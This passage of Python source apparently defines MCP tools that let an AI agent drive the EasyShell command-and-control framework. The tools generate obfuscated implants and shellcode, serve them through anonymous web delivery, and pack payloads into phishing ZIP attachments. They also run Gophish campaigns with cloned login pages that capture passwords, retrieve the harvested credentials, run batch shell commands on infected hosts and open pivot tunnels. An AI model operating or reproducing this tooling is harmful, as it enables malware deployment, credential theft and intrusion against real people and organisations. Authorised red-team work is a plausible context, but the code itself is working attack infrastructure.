        status = "运行" if w.get("Status") == 1 else "停止"
        url = w.get("DownloadURL") or w.get("downloadURL") or ""
        lines.append(
            "  %-5s | %-12s | %-15s | %-4s | %s"
            % (
                str(w.get("ListeningPort", "?"))[:5],
                f"{w.get('OS','?')}/{w.get('Arch','?')}"[:12],
                str(w.get("ListenerConfig", "?"))[:15],
                status,
                str(url)[:40],
            )
        )
    return "\n".join(lines)


# ============================================================
# 载荷生成 / Web 投递 / Shellcode / 钓鱼 Hub
# ============================================================

@mcp.tool()
async def easyshell_gen_payload(
    os_type: str,
    arch_type: str,
    listener: str,
    output_path: str,
    pass_phrase: str = "",
    implant_lang: str = "rust",
    legacy_upx: bool = False,
    remark: str = "MCP 生成载荷",
    outbound_proxy: str = "",
) -> str:
    """生成植入体 PE/ELF 并保存到本机（对应 Web /Server 客户端生成）。

    Args:
        os_type: windows | linux | darwin
        arch_type: amd64 | 386 | arm64 等
        listener: 监听器，格式 protocol://host:port
        output_path: 本机保存路径
        pass_phrase: 植入体连接密码（可选）
        implant_lang: rust | go（go 仅 windows）
        legacy_upx: 是否 UPX 压缩
        remark: 签发备注（必填，<=128 字符；写进「已签发」台账，默认「MCP 生成载荷」）
        outbound_proxy: 出口代理（级联用），如 tcp://192.168.2.3:10800 —— 与控制台
            「级联上线 → 出口代理」一致；留空就是直连载荷。
            **级联上线时这里必须填桥地址**（easyshell_cascade_bridge 的返回），
            否则生成的客户端去直连 TeamServer，内网子机永远上不来。
    """
    api = _get_api()
    body = {
        "osType": os_type.strip(),
        "archType": arch_type.strip(),
        "listener": _normalize_listener(listener),
        "pass": pass_phrase,
        "implantLang": implant_lang.strip() or "rust",
        "legacyUpx": legacy_upx,
        "remark": (remark.strip() or "MCP 生成载荷")[:128],
    }
    proxy = str(outbound_proxy or "").strip()
    if proxy:
        if not re.match(r"^(tcp|socks5|http|https)://\S+:\d+", proxy):
            return (
                f"outbound_proxy 格式不对: {proxy!r}；应为 tcp://<跳板机IP>:<桥端口>"
                "（easyshell_cascade_bridge 的返回地址）或 socks5://host:port"
            )
        body["outboundProxy"] = proxy
    try:
        data = await api.download_binary("client/GenServer", json_body=body, timeout=300)
    except Exception as e:
        return f"生成失败: {e}"
    if not data or len(data) < 64:
        return "生成失败: 响应为空或过短"
    p = Path(output_path)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(data)
    tail = f"；出口代理={proxy}" if proxy else ""
    return f"已生成 {len(data)} bytes → {output_path}（{os_type}/{arch_type} {implant_lang}{tail}）"


@mcp.tool()
async def easyshell_gen_shellcode(
    listener: str,
    output_path: str,
    os_type: str = "windows",
    arch_type: str = "amd64",
    pass_phrase: str = "",
    use_sgn: bool = False,
    remark: str = "MCP 生成 shellcode",
) -> str:
    """生成 stageless shellcode 并保存到本机。

    Args:
        listener: protocol://host:port
        output_path: 本机 .bin 保存路径
        os_type: 默认 windows
        arch_type: amd64 | 386
        pass_phrase: 连接密码
        use_sgn: 是否 SGN 混淆
        remark: 签发备注（必填，<=128 字符，与服务端台账一致）
    """
    api = _get_api()
    body = {
        "osType": os_type.strip(),
        "archType": arch_type.strip(),
        "listener": _normalize_listener(listener),
        "pass": pass_phrase,
        "format": "bin",
        "sgn": use_sgn,
        "remark": (remark.strip() or "MCP 生成 shellcode")[:128],
    }
    try:
        data = await api.download_binary("shellcode/stageless", json_body=body, timeout=300)
    except Exception as e:
        return f"生成失败: {e}"
    if not data:
        return "生成失败: 空响应"
    p = Path(output_path)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(data)
    return f"已生成 shellcode {len(data)} bytes → {output_path}"


@mcp.tool()
async def easyshell_start_webdelivery(
    listener: str,
    os_name: str,
    arch: str,
    port: str,
    filename: str = "",
    pass_phrase: str = "",
    use_sgn: bool = False,
    unlock_anonymous: bool = True,
    unlock_seconds: int = 900,
    outbound_proxy: str = "",
    download_host: str = "",
) -> str:
    """启动 Web 投递（HTTP 下载植入体）。

    注意：投递端口的下载默认**是关的**——系统设置 `webdelivery_anonymous_enabled` 关着时，
    GET /<文件名> 直接 404（服务端 gatedWebDeliveryBytesHandler → http.NotFound）。
    所以本工具默认顺手开一个 900 秒（15 分钟）的临时匿名窗口，过期后需
    easyshell_webdelivery_control('temp-unlock') 重新开，或到系统设置开永久开关。

    级联场景：Web 投递只是**兜底**（首选 easyshell_cascade_deliver）。真要用时：
      · outbound_proxy 必须填桥地址，否则载荷是直连的；
      · download_host 填子机可达的地址（通常是跳板机 IP + 中继端口），
        并把投递端口中继过去（easyshell_start_backward_tunnel）。

    Args:
        listener: protocol://connectAddress
        os_name: windows | linux | darwin
        arch: amd64 | 386 | arm64
        port: TeamServer 上 Web 投递监听端口（未被占用）
        filename: 下载文件名（可空，自动默认）
        pass_phrase: 植入体密码
        use_sgn: stage 模式 SGN（若适用）
        unlock_anonymous: 启动后是否开临时匿名下载窗口（默认 True）
        unlock_seconds: 临时窗口时长，默认 900，上限 3600
        outbound_proxy: 出口代理（级联桥地址），留空=直连载荷
        download_host: 下载 URL 用的主机名/IP（子机视角）；留空=监听器 ConnectAddress
    """
    api = _get_api()
    body = {
        "listener": _normalize_listener(listener),
        "os": os_name.strip(),
        "arch": arch.strip(),
        "port": str(port).strip(),
        "filename": filename.strip(),
        "pass": pass_phrase,
        "sgn": use_sgn,
    }
    proxy = str(outbound_proxy or "").strip()
    if proxy:
        body["outboundProxy"] = proxy
    if str(download_host or "").strip():
        body["download_host"] = str(download_host).strip()
    resp = await api.post("webdelivery/start", json_body=body)
    if not _ok(resp):
        return f"失败: {_err(resp)}"

    await asyncio.sleep(0.5)
    lst = await api.get("webdelivery/list")
    url = ""
    if _ok(lst):
        for w in lst.get("data") or []:
            if str(w.get("ListeningPort", "")) == str(port):
                url = w.get("ServerAddress") or w.get("DownloadURL") or ""
                break
    lines = [f"Web 投递已启动 端口 {port}" + (f"\n下载: {url}" if url else "")]

    settings = await _settings_map(api)
    if _bool_setting(settings, "webdelivery_anonymous_enabled"):
        lines.append("下载窗口: 系统设置 webdelivery_anonymous_enabled 已开（永久，不会 404）")
    elif unlock_anonymous:
        sec = _clamp_unlock_seconds(unlock_seconds)
        u = await api.post(
            "webdelivery/temp-unlock", json_body={"port": str(port), "durationSeconds": sec}
        )
        if _ok(u):
            d = u.get("data") or {}
            lines.append(
                f"下载窗口: 已临时开放 {d.get('seconds', sec)} 秒（至 {_fmt_until(d.get('until') or 0)}）；"
                "过期后下载 404，重新 temp-unlock 即可"
            )
        else:
            lines.append(f"下载窗口: 开窗失败 → {_err(u)}（目标下载会 404）")
    else:
        lines.append("下载窗口: 未开窗（unlock_anonymous=False）；系统永久开关未开时下载 404")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_webdelivery_control(action: str, port: str, duration_seconds: int = 900) -> str:
    """控制 Web 投递：close | delete | open | temp-unlock | temp-revoke。

    temp-unlock 用于放行匿名下载（默认 900 秒 = 15 分钟）：系统设置
    `webdelivery_anonymous_enabled` 关着时，没窗口的下载一律 404。

    Args:
        action: close/delete/open/temp-unlock/temp-revoke
        port: Web 投递端口
        duration_seconds: 仅 temp-unlock 生效，默认 900，上限 3600
    """
    api = _get_api()
    action = action.strip().lower()
    port = str(port).strip()
    path_map = {
        "close": "webdelivery/close",
        "delete": "webdelivery/delete",
        "open": "webdelivery/open",
        "temp-unlock": "webdelivery/temp-unlock",
        "temp-revoke": "webdelivery/temp-revoke",
    }
    if action not in path_map:
        return "action 必须是 close / delete / open / temp-unlock / temp-revoke"
    body: dict = {"port": port}
    if action == "temp-unlock":
        body["durationSeconds"] = _clamp_unlock_seconds(duration_seconds)
    resp = await api.post(path_map[action], json_body=body)
    if not _ok(resp):
        return f"失败: {_err(resp)}"
    if action == "temp-unlock":
        d = resp.get("data") or {}
        return (
            f"Web 投递 {port} 已 temp-unlock：{d.get('seconds', body.get('durationSeconds'))} 秒"
            f"（至 {_fmt_until(d.get('until') or 0)}）"
        )
    return f"Web 投递 {port} 已 {action}"


@mcp.tool()
async def easyshell_gophish_status() -> str:
    """查询邮件钓鱼模块启用状态与钓鱼服务监听地址。"""
    api = _get_api()
    resp = await api.get("gophish-hub/status")
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    d = resp.get("data") or {}
    lines = [
        "邮件钓鱼模块",
        f"  启用: {d.get('enabled', '?')}",
        f"  就绪: {d.get('ready', '?')}",
    ]
    if d.get("phish_listen"):
        lines.append(f"  钓鱼监听: {d.get('phish_listen')}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_gophish_build_attachment(
    listener: str,
    os_type: str = "windows",
    arch_type: str = "amd64",
    payload_type: str = "stage_pe",
    zip_password: str = "",
    output_path: str = "",
) -> str:
    """为钓鱼模板生成载荷 ZIP 附件（EasyShell GenServer + 压缩）。

    Args:
        listener: protocol://host:port
        os_type: windows | linux | darwin
        arch_type: amd64 | 386 | arm64
        payload_type: stageless | stage_pe
        zip_password: ZIP 密码（可选）
        output_path: 若提供则保存 ZIP 到本机
    """
    api = _get_api()
    body = {
        "payloadType": payload_type.strip(),
        "listener": _normalize_listener(listener),
        "architectures": [{
            "osType": os_type.strip(),
            "archType": arch_type.strip(),
            "zipPassword": zip_password,
        }],
    }
    resp = await api.post("gophish-hub/build-attachment", json_body=body)
    if not _ok(resp):
        return f"生成失败: {_err(resp)}"
    data = resp.get("data") or {}
    att = data.get("attachment") or {}
    name = att.get("name") or data.get("zip_name") or "attachment.zip"
    b64 = att.get("content") or ""
    size = data.get("zip_bytes") or 0
    lines = [f"附件已生成: {name} ({size} bytes)", f"  架构: {os_type}/{arch_type}", f"  类型: {payload_type}"]
    if data.get("has_password"):
        lines.append("  含 ZIP 密码")
    if output_path.strip() and b64:
        raw = base64.b64decode(b64)
        p = Path(output_path.strip())
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(raw)
        lines.append(f"  已保存 → {output_path}")
    elif b64:
        lines.append("  （未指定 output_path，仅返回元数据；可在 Web 模板编辑器一键插入）")
    return "\n".join(lines)


# ============================================================
# 邮件钓鱼（内嵌 Gophish）— 资源 CRUD / 活动 / 结果 / 导入
#
# 全部走 /prod-api/api/gophish/api/* 代理（白名单见
# easyshell_server/internal/gophish/proxy_security.go）。该前缀在
# easyshell_server/internal/middleware/api_crypto.go 里跳过 AES 封装，因此
# 请求体与响应都是明文 JSON：这里统一 skip_encrypt=True，认证只靠
# Authorization2 JWT，后端自己注入 X-EasyShell-Username + 签名头。
# 集合路径必须带尾斜杠（/api/smtp/、/api/groups/…），单对象是 /api/smtp/{id}。
# ============================================================

_GOPHISH_RESOURCES = {
    "smtp": "smtp",
    "smtps": "smtp",
    "sending_profile": "smtp",
    "sending-profiles": "smtp",
    "sendingprofiles": "smtp",
    "group": "groups",
    "groups": "groups",
    "template": "templates",
    "templates": "templates",
    "page": "pages",
    "pages": "pages",
    "campaign": "campaigns",
    "campaigns": "campaigns",
}

_GOPHISH_RESOURCE_HELP = "smtp | groups | templates | pages | campaigns"


def _gp_segment(resource: str) -> str:
    key = str(resource or "").strip().lower()
    seg = _GOPHISH_RESOURCES.get(key)
    if not seg:
        raise ValueError(f"resource 必须是 {_GOPHISH_RESOURCE_HELP} 之一，收到: {resource!r}")
    return seg


def _gp_payload(payload: str, *, allow_empty: bool = False) -> dict:
    text = (payload or "").strip()
    if not text:
        if allow_empty:
            return {}
        raise ValueError("payload 不能为空（需要 JSON 对象字符串）")
    try:
        data = json.loads(text)
    except json.JSONDecodeError as exc:
        raise ValueError(f"payload 不是合法 JSON: {exc}") from exc
    if not isinstance(data, dict):
        raise ValueError("payload 必须是 JSON 对象（{...}）")
    return data


async def _gp_call(
    api: EasyShellAPI,
    method: str,
    path: str,
    body: "Any" = None,
    params: Optional[dict] = None,
) -> tuple["Any", Optional[str]]:
    """发一次 gophish 代理请求；返回 (json, 错误文案)。"""
    try:
        resp = await api.request(method, path, json_body=body, params=params, skip_encrypt=True)
        return resp, None
    except httpx.ConnectError as exc:
        return None, f"连接失败: {exc}（TeamServer 没启动，或 EASYSHELL_URL 指向不对）"
    except Exception as exc:  # httpx.HTTPStatusError / RuntimeError
        detail = ""
        r = getattr(exc, "response", None)
        if r is not None:
            try:
                detail = (r.text or "").strip()[:800]
            except Exception:
                detail = ""
        return None, f"{exc}" + (f" | {detail}" if detail else "")


def _gp_summary_line(seg: str, item: dict) -> str:
    iid = item.get("id", "?")
    name = item.get("name") or "(未命名)"
    if seg == "smtp":
        return (
            f"[{iid}] {name} | host={item.get('host', '')}"
            f" | from={item.get('from_address', '')} | user={item.get('username', '')}"
        )
    if seg == "groups":
        return f"[{iid}] {name} | 目标 {len(item.get('targets') or [])} 人"
    if seg == "templates":
        return f"[{iid}] {name} | 主题: {item.get('subject', '')}"
    if seg == "pages":
        cap = "捕获凭据" if item.get("capture_credentials") else "不捕获"
        return f"[{iid}] {name} | {cap} | redirect={item.get('redirect_url') or '-'}"
    return (
        f"[{iid}] {name} | status={item.get('status', '')}"
        f" | launch={item.get('launch_date', '')} | url={item.get('url', '')}"
    )


@mcp.tool()
async def easyshell_gophish_list(resource: str, id: int = 0) -> str:
    """列出/读取邮件钓鱼资源：SMTP、用户组、模板、落地页、活动。

    Args:
        resource: smtp | groups | templates | pages | campaigns
        id: >0 时读取单个对象完整 JSON；0 表示列表
    """
    api = _get_api()
    try:
        seg = _gp_segment(resource)
    except ValueError as exc:
        return str(exc)
    path = f"gophish/api/{seg}/{id}" if id > 0 else f"gophish/api/{seg}/"
    data, err = await _gp_call(api, "GET", path)
    if err:
        return f"查询失败: {err}"
    if id > 0:
        if not data:
            return f"{seg} #{id} 不存在"
        return f"{seg} #{id}:\n" + _truncate(json.dumps(data, ensure_ascii=False, indent=2), 8000)
    items = data if isinstance(data, list) else (data.get("data") if isinstance(data, dict) else None)
    if not isinstance(items, list):
        items = []
    if not items:
        return f"{seg}: 暂无记录（模块未启用时也会空，先 easyshell_gophish_status 看 enabled/ready）"
    lines = [f"{seg}: {len(items)} 条"]
    lines += ["  " + _gp_summary_line(seg, it if isinstance(it, dict) else {}) for it in items]
    return "\n".join(lines)


@mcp.tool()
async def easyshell_gophish_create(resource: str, payload: str) -> str:
    """新建钓鱼资源（POST /gophish/api/{resource}/）。

    payload 是 JSON 对象字符串，常用字段：
      smtp:
        {"name":"Corp SMTP","interface_type":"smtp","host":"smtp.example.com:465",
         "username":"u","password":"p","from_address":"it@example.com",
         "from_display_name":"IT 服务台","ignore_cert_errors":false,
         "headers":[{"key":"X-Mailer","value":"CorpMailer"}]}
      groups:
        {"name":"财务部","targets":[{"email":"a@example.com","first_name":"三",
         "last_name":"张","position":"会计"}]}
      templates:
        {"name":"VPN 过期","subject":"【紧急】VPN 证书即将过期",
         "html":"<p><a href='{{.URL}}'>立即续期</a></p>","text":"...",
         "envelope_sender":"it@example.com",
         "attachments":[{"name":"update.zip","type":"application/zip","content":"<base64>"}]}
      pages:
        {"name":"仿 OWA 登录","html":"<form ...>","capture_credentials":true,
         "capture_passwords":true,"redirect_url":"https://example.com"}
      campaigns:
        {"name":"2026Q4 演练","url":"https://phish.example.com",
         "template":{"name":"VPN 过期"},"page":{"name":"仿 OWA 登录"},
         "smtp":{"name":"Corp SMTP"},"groups":[{"name":"财务部"}],
         "send_rate":30,"launch_date":"2026-12-01T09:00:00Z",
         "send_by_date":"2026-12-01T18:00:00Z"}
      注意：campaign 的 template/page/smtp/groups 都按 name 解析；page 可留空
      （纯附件或纯文本演练）。模板附件可用 easyshell_gophish_build_attachment 生成。
    """
    api = _get_api()
    try:
        seg = _gp_segment(resource)
        body = _gp_payload(payload)
    except ValueError as exc:
        return str(exc)
    data, err = await _gp_call(api, "POST", f"gophish/api/{seg}/", body)
    if err:
        return f"创建失败: {err}"
    iid = data.get("id") if isinstance(data, dict) else "?"
    name = data.get("name") if isinstance(data, dict) else ""
    tail = ""
    if seg == "campaigns":
        tail = f"\n  已进入队列，launch_date={data.get('launch_date', '')}；用 easyshell_gophish_campaign_results 看进展"
    return f"已创建 {seg} #{iid} {name}" + tail


@mcp.tool()
async def easyshell_gophish_update(resource: str, id: int, payload: str) -> str:
    """修改钓鱼资源（PUT /gophish/api/{resource}/{id}，body 需带完整对象）。

    Args:
        resource: smtp | groups | templates | pages | campaigns
        id: 资源 ID
        payload: 完整 JSON 对象（先 easyshell_gophish_list 取原对象，改字段后回写）
    """
    api = _get_api()
    try:
        seg = _gp_segment(resource)
        body = _gp_payload(payload)
    except ValueError as exc:
        return str(exc)
    body.setdefault("id", id)
    data, err = await _gp_call(api, "PUT", f"gophish/api/{seg}/{id}", body)
    if err:
        return f"更新失败: {err}"
    return f"已更新 {seg} #{id} {data.get('name', '') if isinstance(data, dict) else ''}".strip()


@mcp.tool()
async def easyshell_gophish_delete(resource: str, id: int) -> str:
    """删除单个钓鱼资源（DELETE /gophish/api/{resource}/{id}）。

    Args:
        resource: smtp | groups | templates | pages | campaigns
        id: 资源 ID
    """
    api = _get_api()
    try:
        seg = _gp_segment(resource)
    except ValueError as exc:
        return str(exc)
    data, err = await _gp_call(api, "DELETE", f"gophish/api/{seg}/{id}")
    if err:
        return f"删除失败: {err}"
    return f"已删除 {seg} #{id}\n" + _truncate(json.dumps(data, ensure_ascii=False), 1200)


@mcp.tool()
async def easyshell_gophish_batch_delete(resource: str, ids: str) -> str:
    """批量删除（POST /gophish/api/{resource}/batch_delete）。

    Args:
        resource: smtp | groups | templates | pages | campaigns
        ids: 逗号分隔的 ID，如 "1,2,3"
    """
    api = _get_api()
    try:
        seg = _gp_segment(resource)
    except ValueError as exc:
        return str(exc)
    try:
        id_list = [int(x.strip()) for x in str(ids).replace("，", ",").split(",") if x.strip()]
    except ValueError:
        return "ids 必须是逗号分隔的整数"
    if not id_list:
        return "ids 不能为空"
    data, err = await _gp_call(api, "POST", f"gophish/api/{seg}/batch_delete", {"ids": id_list})
    if err:
        return f"批量删除失败: {err}"
    return f"{seg} 批量删除结果:\n" + _truncate(json.dumps(data, ensure_ascii=False, indent=2), 4000)


@mcp.tool()
async def easyshell_gophish_dashboard() -> str:
    """钓鱼总览：活动统计 + 各组/模板/落地页/SMTP 数量。"""
    api = _get_api()
    out: list[str] = []
    summary, err = await _gp_call(api, "GET", "gophish/api/campaigns/summary")
    if err:
        return f"查询失败: {err}"
    stats = (summary or {}).get("stats") if isinstance(summary, dict) else None
    if isinstance(stats, dict):
        out.append(
            "活动总计: 发送 {sent} / 打开 {opened} / 点击 {clicked} / 提交 {submitted_data}"
            " / 举报 {email_reported} / 错误 {error}".format(
                sent=stats.get("sent", 0),
                opened=stats.get("opened", 0),
                clicked=stats.get("clicked", 0),
                submitted_data=stats.get("submitted_data", 0),
                email_reported=stats.get("email_reported", 0),
                error=stats.get("error", 0),
            )
        )
    for seg in ("campaigns", "groups", "templates", "pages", "smtp"):
        data, lerr = await _gp_call(api, "GET", f"gophish/api/{seg}/")
        if lerr:
            out.append(f"  {seg}: 读取失败 {lerr}")
        else:
            out.append(f"  {seg}: {len(data) if isinstance(data, list) else 0} 条")
    return "\n".join(out)


@mcp.tool()
async def easyshell_gophish_campaign_results(id: int, show_submissions: bool = True) -> str:
    """读取活动结果：统计、收件人状态分布、落地页提交的凭据。

    Args:
        id: 活动 ID
        show_submissions: 是否展开 timeline 里 Submitted Data 的字段
    """
    api = _get_api()
    data, err = await _gp_call(api, "GET", f"gophish/api/campaigns/{id}/results")
    if err:
        return f"查询失败: {err}"
    if not isinstance(data, dict):
        return f"活动 #{id} 无结果数据（可能还在 creating/queued）"
    lines = [f"活动 #{id} {data.get('name', '')} | status={data.get('status', '')}"]
    summary, _ = await _gp_call(api, "GET", f"gophish/api/campaigns/{id}/summary")
    stats = (summary or {}).get("stats") if isinstance(summary, dict) else None
    if isinstance(stats, dict):
        lines.append(
            "  统计: 发送 {sent} / 打开 {opened} / 点击 {clicked} / 提交 {submitted_data}"
            " / 举报 {email_reported} / 错误 {error}".format(
                sent=stats.get("sent", 0),
                opened=stats.get("opened", 0),
                clicked=stats.get("clicked", 0),
                submitted_data=stats.get("submitted_data", 0),
                email_reported=stats.get("email_reported", 0),
                error=stats.get("error", 0),
            )
        )
    results = data.get("results") or []
    timeline = data.get("timeline") or []
    counts: dict[str, int] = {}
    for r in results:
        st = str((r or {}).get("status") or "Unknown")
        counts[st] = counts.get(st, 0) + 1
    if counts:
        lines.append("  收件人: " + ", ".join(f"{k}×{v}" for k, v in sorted(counts.items())))
    subs: list[tuple[str, str]] = []
    for ev in timeline:
        if not isinstance(ev, dict):
            continue
        msg = str(ev.get("message") or "")
        if "Submitted" not in msg:
            continue
        details = ev.get("details") or ""
        rendered = details
        if isinstance(details, str) and details.strip().startswith("{"):
            try:
                payload = json.loads(details)
                keep = {k: v for k, v in payload.items() if str(k).lower() != "__original_url"}
                rendered = json.dumps(keep, ensure_ascii=False)
            except json.JSONDecodeError:
                rendered = details
        subs.append((str(ev.get("email") or "-"), str(rendered)))
    if subs and show_submissions:
        lines.append(f"  捕获提交 {len(subs)} 条:")
        for email, rendered in subs[:50]:
            lines.append(f"    - {email}: {rendered[:400]}")
        if len(subs) > 50:
            lines.append(f"    …其余 {len(subs) - 50} 条省略")
    elif subs:
        lines.append(f"  捕获提交 {len(subs)} 条（show_submissions=false 已隐藏明细）")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_gophish_campaign_control(action: str, id: int) -> str:
    """活动控制：complete（结束归档）| retry_failed（重投失败收件人）。

    Args:
        action: complete | retry_failed
        id: 活动 ID
    """
    api = _get_api()
    act = str(action or "").strip().lower()
    if act in ("complete", "finish", "stop"):
        path, act = f"gophish/api/campaigns/{id}/complete", "complete"
    elif act in ("retry_failed", "retry-failed", "retry"):
        path, act = f"gophish/api/campaigns/{id}/results/retry_failed", "retry_failed"
    else:
        return "action 必须是 complete / retry_failed"
    data, err = await _gp_call(api, "POST", path)
    if err:
        return f"操作失败: {err}"
    return f"活动 #{id} 已执行 {act}\n" + _truncate(json.dumps(data, ensure_ascii=False), 2000)


@mcp.tool()
async def easyshell_gophish_send_test_email(
    smtp_id: int,
    email: str,
    template_id: int = 0,
    url: str = "",
) -> str:
    """用指定 SMTP 配置发一封测试邮件（POST /gophish/api/util/send_test_email）。

    Args:
        smtp_id: 发送配置 ID（easyshell_gophish_list("smtp")）
        email: 收件人
        template_id: 可选，>0 时用该模板的主题/正文/附件；0 用内置默认文案
        url: 可选，模板里 {{.URL}} 的替换值（一般填钓鱼监听地址）
    """
    api = _get_api()
    to = str(email or "").strip()
    if not to:
        return "email 不能为空"
    smtp, err = await _gp_call(api, "GET", f"gophish/api/smtp/{smtp_id}")
    if err or not isinstance(smtp, dict) or not smtp.get("host"):
        return f"读取 SMTP #{smtp_id} 失败: {err or '记录不存在'}"
    body: dict = {
        "smtp": smtp,
        "url": url.strip(),
        "email": to,
        "first_name": "Test",
        "last_name": "User",
        "position": "QA",
    }
    if template_id > 0:
        tmpl, terr = await _gp_call(api, "GET", f"gophish/api/templates/{template_id}")
        if terr or not isinstance(tmpl, dict) or not tmpl.get("name"):
            return f"读取模板 #{template_id} 失败: {terr or '记录不存在'}"
        body["template"] = tmpl
    data, err = await _gp_call(api, "POST", "gophish/api/util/send_test_email", body)
    if err:
        return f"测试邮件发送失败: {err}"
    msg = data.get("message") if isinstance(data, dict) else ""
    return f"已提交测试邮件 → {to}（SMTP #{smtp_id}）" + (f"\n  {msg}" if msg else "")


@mcp.tool()
async def easyshell_gophish_import_group(csv_text: str, group_name: str = "") -> str:
    """解析用户组 CSV（multipart /gophish/api/import/group），可选直接建组。

    CSV 表头需含 Email 列（First Name / Last Name / Position 可选），例如：
        First Name,Last Name,Email,Position
        三,张,a@example.com,会计

    Args:
        csv_text: CSV 文本内容
        group_name: 非空则用解析结果直接创建用户组
    """
    text = (csv_text or "").strip()
    if not text:
        return "csv_text 不能为空"
    api = _get_api()
    try:
        data = await api.upload_multipart(
            "gophish/api/import/group",
            fields={},
            file_field="file",
            file_content=text.encode("utf-8"),
            filename="group.csv",
        )
    except httpx.ConnectError as exc:
        return f"连接失败: {exc}（TeamServer 没启动，或 EASYSHELL_URL 指向不对）"
    except Exception as exc:
        return f"CSV 解析失败: {exc}"
    targets = data if isinstance(data, list) else []
    valid = [t for t in targets if isinstance(t, dict) and t.get("email")]
    if not valid:
        return "CSV 未解析出有效收件人（表头需要 Email 列）"
    lines = [f"解析到 {len(valid)} 个收件人"]
    for t in valid[:20]:
        who = f"{t.get('first_name', '')}{t.get('last_name', '')}".strip()
        lines.append(f"  - {t.get('email')}" + (f" ({who})" if who else ""))
    if len(valid) > 20:
        lines.append(f"  …其余 {len(valid) - 20} 个省略")
    if str(group_name).strip():
        created, err = await _gp_call(
            api, "POST", "gophish/api/groups/", {"name": group_name.strip(), "targets": valid}
        )
        if err:
            lines.append(f"建组失败: {err}")
        elif isinstance(created, dict):
            lines.append(f"已建组 #{created.get('id')} {created.get('name', '')}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_gophish_import_site(url: str, include_resources: bool = False) -> str:
    """克隆目标站点 HTML 作为落地页素材（POST /gophish/api/import/site）。

    Args:
        url: 目标站点 URL
        include_resources: True 时内联静态资源（体积大，一般 false 走 base href）
    """
    api = _get_api()
    target = str(url or "").strip()
    if not target:
        return "url 不能为空"
    data, err = await _gp_call(
        api, "POST", "gophish/api/import/site",
        {"url": target, "include_resources": bool(include_resources)},
    )
    if err:
        return f"克隆失败: {err}"
    html = (data or {}).get("html") if isinstance(data, dict) else ""
    if not html:
        return "克隆返回空 HTML"
    head = html[:1200]
    return f"已克隆 {target}（{len(html)} 字符），前 1200 字符：\n{head}\n…（完整 HTML 可用 easyshell_gophish_create('pages', ...) 回填）"


@mcp.tool()
async def easyshell_gophish_import_email(eml_text: str, convert_links: bool = False) -> str:
    """把 EML 原文转成模板字段（POST /gophish/api/import/email，上限 20MB）。

    Args:
        eml_text: 完整 EML 原文（含头与正文）
        convert_links: True 时把所有 <a href> 换成 {{.URL}}
    """
    api = _get_api()
    content = str(eml_text or "")
    if not content.strip():
        return "eml_text 不能为空"
    data, err = await _gp_call(
        api, "POST", "gophish/api/import/email",
        {"content": content, "convert_links": bool(convert_links)},
    )
    if err:
        return f"解析失败: {err}"
    if not isinstance(data, dict):
        return f"解析返回: {str(data)[:500]}"
    return "\n".join([
        f"主题: {data.get('subject', '')}",
        f"正文长度: text={len(data.get('text') or '')} html={len(data.get('html') or '')}",
        "（用 easyshell_gophish_create('templates', payload) 落地成模板）",
    ])


# ============================================================
# 客户端分组 / 批量命令
# ============================================================

@mcp.tool()
async def easyshell_list_client_groups() -> str:
    """列出所有客户端分组名。"""
    api = _get_api()
    resp = await api.get("client/groups")
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    groups = resp.get("data") or []
    if not groups:
        return "暂无分组（未分组的植入体 group 为空）"
    return "客户端分组:\n" + "\n".join(f"  - {g}" for g in groups)


@mcp.tool()
async def easyshell_set_client_group(uid: str, group: str) -> str:
    """将植入体归入指定分组（空字符串=移出分组）。"""
    api = _get_api()
    resp = await api.post("client/group", json_body={"uid": uid.strip(), "group": group.strip()})
    if _ok(resp):
        return f"UID {uid} → 分组「{group or '(无)'}」"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_batch_exec(
    uids: str,
    command: str,
    timeout: int = 60,
    concurrency: int = 3,
) -> str:
    """对多台在线植入体下发相同命令（顺序/有限并发，适合分组批量）。

    Args:
        uids: 逗号或空格分隔的 UID 列表
        command: Shell 命令
        timeout: 单台最长等待秒数
        concurrency: 并发数 1–5
    """
    uid_list = [u.strip() for u in re.split(r"[,\s]+", uids.strip()) if u.strip()]
    if not uid_list:
        return "uids 为空"
    concurrency = max(1, min(concurrency, 5))
    sem = asyncio.Semaphore(concurrency)
    results: list[str] = []

    async def _one(uid: str) -> None:
        async with sem:
            out = await easyshell_exec_cmd(uid, command, timeout=timeout)
            snippet = _truncate(out.replace("\n", " "), 200)
            results.append(f"[{uid[:10]}] {snippet}")

    await asyncio.gather(*[_one(u) for u in uid_list])
    header = f"批量执行 {len(uid_list)} 台，并发 {concurrency}:\n" + "-" * 60
    return header + "\n" + "\n".join(results)


@mcp.tool()
async def easyshell_start_tcp_tunnel(
    uid: str,
    local_port: int,
    target_addr: str,
    group_key: str = "",
    purpose: str = "",
) -> str:
    """创建 TCP 端口转发隧道（TeamServer 本地端口 → 植入体侧目标）。

    Args:
        uid: 植入体 UID
        local_port: TeamServer 监听端口，0=自动
        target_addr: 植入体可达的目标 host:port
        group_key: 负载组键；同端口多 implant 轮询（TCP 组内 target 须一致）
        purpose: 这条隧道的用途，会显示在控制台隧道表里；不填会由服务端补默认说明
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    if local_port <= 0:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("127.0.0.1", 0))
        local_port = s.getsockname()[1]
        s.close()
    resp = await api.post("socks5/start", json_body={
        "uid": uid,
        "Socks5port": str(local_port),
        "UserName": "",
        "Password": "",
        "Type": "forward",
        "TargetAddr": target_addr.strip(),
        "GroupKey": group_key.strip(),
        **_tunnel_remark(purpose),
    })
    if _ok(resp):
        route_hint = _format_route_hint(await _fetch_tunnel_route(api, uid))
        _tunnels[str(local_port)] = {
            "uid": uid, "port": local_port, "type": "forward", "target": target_addr,
            "group_key": group_key.strip(), "purpose": purpose.strip(),
        }
        gk = f" group={group_key}" if group_key.strip() else ""
        return (
            f"正向转发就绪: 127.0.0.1:{local_port} → {target_addr}（出口 {uid[:10]}…）{gk}\n"
            f"{_tunnel_purpose_line(purpose)}\n{route_hint}"
        )
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_get_tunnel_route(uid: str) -> str:
